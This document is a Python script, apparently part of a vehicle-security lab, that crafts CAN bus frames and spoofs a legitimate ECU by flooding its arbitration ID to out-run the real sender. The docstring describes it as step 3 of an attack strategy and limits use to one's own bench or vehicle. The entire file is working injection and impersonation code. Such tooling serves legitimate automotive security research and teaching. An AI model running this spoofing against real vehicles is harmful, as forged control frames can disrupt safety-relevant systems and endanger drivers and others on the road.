#!/usr/bin/env python3
"""
can_injector.py — craft and send CAN frames, optionally impersonating a known sender.

This is step 3 of the attack strategy: introduce an attacker-controlled node that emits
fabricated frames using the SAME arbitration ID as a legitimate ECU. If a receiver trusts
the ID alone, it cannot tell this node from the real sender — the CAN "trust problem".

Only use against your own bench / vehicle. See ../docs/SAFETY.md.

Examples:
    # send one frame
    python can_injector.py --id 0x3A1 --data DEADBEEF

    # flood the ID faster than the real ECU to win arbitration (spoof mode)
    python can_injector.py --id 0x3A1 --data 01FF --spoof --rate 0.005
"""
import argparse
import time

import can


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description="Inject / spoof CAN frames.")
    p.add_argument("--channel", default="vcan0", help="CAN interface (default: vcan0)")
    p.add_argument("--interface", default="socketcan", help="python-can backend")
    p.add_argument("--id", required=True, type=lambda x: int(x, 0), help="arbitration ID, e.g. 0x3A1")
    p.add_argument("--data", required=True, help="payload as hex, e.g. DEADBEEF (0-8 bytes)")
    p.add_argument("--extended", action="store_true", help="use 29-bit extended ID")
    p.add_argument("--spoof", action="store_true", help="repeat continuously to out-run the real sender")
    p.add_argument("--rate", type=float, default=0.1, help="seconds between frames in --spoof mode")
    p.add_argument("--count", type=int, default=0, help="stop after N frames in --spoof mode (0 = forever)")
    return p.parse_args()


def main() -> None:
    args = parse_args()
    payload = bytes.fromhex(args.data)
    if len(payload) > 8:
        raise SystemExit("Classic CAN payload is max 8 bytes.")

    msg = can.Message(arbitration_id=args.id, data=payload, is_extended_id=args.extended)

    with can.Bus(channel=args.channel, interface=args.interface) as bus:
        if not args.spoof:
            bus.send(msg)
            print(f"[+] Sent {args.id:X} #{payload.hex().upper()}")
            return

        print(f"[+] Spoofing {args.id:X} every {args.rate}s. Ctrl-C to stop.")
        sent = 0
        try:
            while args.count == 0 or sent < args.count:
                bus.send(msg)
                sent += 1
                time.sleep(args.rate)
        except KeyboardInterrupt:
            pass
        print(f"\n[+] Sent {sent} frames.")


if __name__ == "__main__":
    main()
